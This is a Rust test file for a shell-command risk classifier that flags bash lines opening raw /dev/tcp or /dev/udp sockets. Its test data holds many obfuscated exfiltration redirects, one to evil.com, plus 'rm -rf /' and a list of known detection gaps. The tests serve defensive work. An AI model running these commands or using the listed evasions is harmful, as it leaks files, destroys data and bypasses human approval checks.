use super::*;

/// Every redirect operator, quoting and expansion form §4.7 names.
#[test]
fn socket_lines_match() {
    for cmd in [
        "cat f > /dev/tcp/1.2.3.4/80",
        "cat f > /dev/udp/1.2.3.4/53",
        "exec 3<>/dev/tcp/h/80",
        "cat f &>/dev/tcp/h/80",
        "cat f 2>/dev/tcp/h/80",
        "cat f >>/dev/tcp/h/80",
        "cat f >| /dev/tcp/h/80",
        "bash -c 'cat f > /dev/tcp/h/80'",
        "eval 'cat f > /dev/tcp/h/80'",
        r#"cat f > "/dev/tcp/h/80""#,
        r#"cat f > /dev/"tcp"/h/80"#,
        r#"cat f > /dev/\tcp/h/80"#,
        "cat f > /DEV/TCP/h/80",
        "p=tcp; cat f > /dev/$p/h/80",
        "cat f > /de${v}/tcp/h/80",
        "d=dev/tcp/h/80; cat f > /$d",
        "cat f > /dev/t*/h/80",
        "cat f > /dev/{tcp,udp}/h/80",
        "cat <<EOF\nexec 3<>/dev/tcp/h/80\nEOF",
        // Backslash-newline is removed before bash splits words.
        "cat </dev/t\\\ncp/127.0.0.1/80",
        "cat </dev/\\\ntcp/127.0.0.1/80",
        "cat < /de\\\nv/tcp/h/80",
        "exec 3<>/dev/t\\\ncp/evil.com/443",
        "echo hi >/dev/u\\\ndp/1.2.3.4/53",
        "cat </\\\ndev/tcp/h/80",
        "cat f > /dev/t\\\ncp/$h/80",
        "cat <\\\n/dev/tcp/127.0.0.1/80",
        // Not a redirect. One ask, never a lower tier (§4.7).
        "grep -c /dev/tcp/ notes.md",
    ] {
        assert!(opens_raw_socket(cmd), "missed: {cmd}");
    }
}

/// Ordinary redirects keep their tier: the floor must not make
/// `cmd > $TMPDIR/out` ask.
#[test]
fn ordinary_lines_do_not_match() {
    for cmd in [
        "cat f > out.txt",
        "python3 x.py > $TMPDIR/out",
        "cmd > $x",
        "cmd 2>/dev/null",
        "cmd > /dev/stderr",
        "cmd > /tmp/$x",
        "cmd 2>&1",
        "diff <(a) <(b)",
        "cat <<EOF\nhi\nEOF",
        "ls /dev/",
    ] {
        assert!(!opens_raw_socket(cmd), "matched: {cmd}");
    }
}

/// The gaps the module doc names. If one of these starts matching, update
/// the doc in the same commit.
#[test]
fn the_documented_gaps_are_still_gaps() {
    for cmd in [
        r"cat f > $'\x2fdev/tcp/h/80'",
        "x=/dev; cat f > $x/tcp/h/80",
        "python3 -c 'import socket; socket.create_connection((\"h\", 80))'",
    ] {
        assert!(!opens_raw_socket(cmd), "now matched, update the doc: {cmd}");
    }
}

/// A run of operators is one redirection, read once. Reading a target from
/// every character of the run made the scan quadratic in the run's length.
#[test]
fn an_operator_run_yields_one_target() {
    const RUN: usize = 4096;
    for op in [">", "<>", ">&"] {
        let cmd = format!("echo hi {}/dev/tcp/h/80", op.repeat(RUN));
        assert_eq!(redirect_targets(&cmd), vec!["/dev/tcp/h/80"], "op: {op}");
    }
}

/// The record names the socket path the line used, not always `/dev/tcp`.
#[test]
fn the_trigger_names_the_path_that_matched() {
    use crate::hitl::tool_tier::{RiskTier, classify_with_trigger};
    let cases = [
        ("cat f > /dev/tcp/h/80", TRIGGER_TCP),
        ("cat f > /dev/udp/h/53", TRIGGER_UDP),
        ("cat </dev/u\\\ndp/h/53", TRIGGER_UDP),
        ("echo x | tee '/dev/udp/h/53'", TRIGGER_UDP),
        ("cat </dev/udp/h/53 >/dev/tcp/h/80", TRIGGER_UDP),
        ("cat f > /dev/t*/h/80", TRIGGER_EITHER),
        ("cat f > /dev/$p/h/80", TRIGGER_EITHER),
        // #2936: a quoted path that comes first wins over a plain one after it.
        ("cat <'/dev/u'dp/h/53 >/dev/tcp/h/80", TRIGGER_UDP),
        ("cat </dev/tcp/h/80 >'/dev/u'dp/h/53", TRIGGER_TCP),
        // An expanded target never names a path, so a later plain one wins.
        ("cat >/dev/$p/h/1 <'/dev/u'dp/h/53", TRIGGER_UDP),
    ];
    for (cmd, want) in cases {
        let input = serde_json::json!({ "command": cmd });
        let (tier, trigger) = classify_with_trigger("bash", Some(&input));
        assert_eq!(tier, RiskTier::NetworkEgress, "{cmd}");
        assert_eq!(trigger.as_deref(), Some(want), "{cmd}");
    }
}

/// Positions are byte offsets on both sides. Each case puts a run of
/// two-byte chars first, so measuring one side in chars instead shifts it
/// ahead of the other and flips the trigger.
#[test]
fn trigger_positions_are_bytes_on_both_sides() {
    use crate::hitl::tool_tier::{RiskTier, classify_with_trigger};
    // Each `é` is 2 bytes and 1 char. The first case stops catching the
    // mix-up at 17 or fewer, the second at 22 or fewer: keep this above both.
    // Both thresholds assume a tie goes to the plain path (`b.0 < a.0` in
    // `socket_trigger`); with `<=` they become 16 and 23.
    const RUN: usize = 32;
    let run = "é".repeat(RUN);
    let cases = [
        // Catches the redirect target measured in chars.
        (
            format!("echo {run} /dev/tcp/ ; cat <'/dev/u'dp/h/53"),
            TRIGGER_TCP,
        ),
        // Catches the plain path measured in chars.
        (
            format!("echo {run} ; cat <'/dev/u'dp/h/53 ; echo /dev/tcp/"),
            TRIGGER_UDP,
        ),
    ];
    for (cmd, want) in cases {
        let input = serde_json::json!({ "command": cmd });
        let (tier, trigger) = classify_with_trigger("bash", Some(&input));
        assert_eq!(tier, RiskTier::NetworkEgress, "{cmd}");
        assert_eq!(trigger.as_deref(), Some(want), "{cmd}");
    }
}

/// #2936: a line already at or above `NetworkEgress` keeps its own tier and
/// trigger; the socket floor is not consulted.
#[test]
fn a_higher_tier_keeps_its_own_trigger() {
    use crate::hitl::tool_tier::{RiskTier, classify_with_trigger};
    let cases = [
        // Exactly `NetworkEgress`: pins `>=`, not `>`.
        ("curl h </dev/udp/h/53", RiskTier::NetworkEgress, "curl"),
        ("sudo cat </dev/tcp/h/80", RiskTier::Privileged, "sudo"),
        ("rm -rf / >/dev/udp/h/53", RiskTier::Destructive, "rm"),
    ];
    for (cmd, want_tier, want_trigger) in cases {
        let input = serde_json::json!({ "command": cmd });
        let (tier, trigger) = classify_with_trigger("bash", Some(&input));
        assert_eq!(tier, want_tier, "{cmd}");
        assert_eq!(trigger.as_deref(), Some(want_trigger), "{cmd}");
    }
}
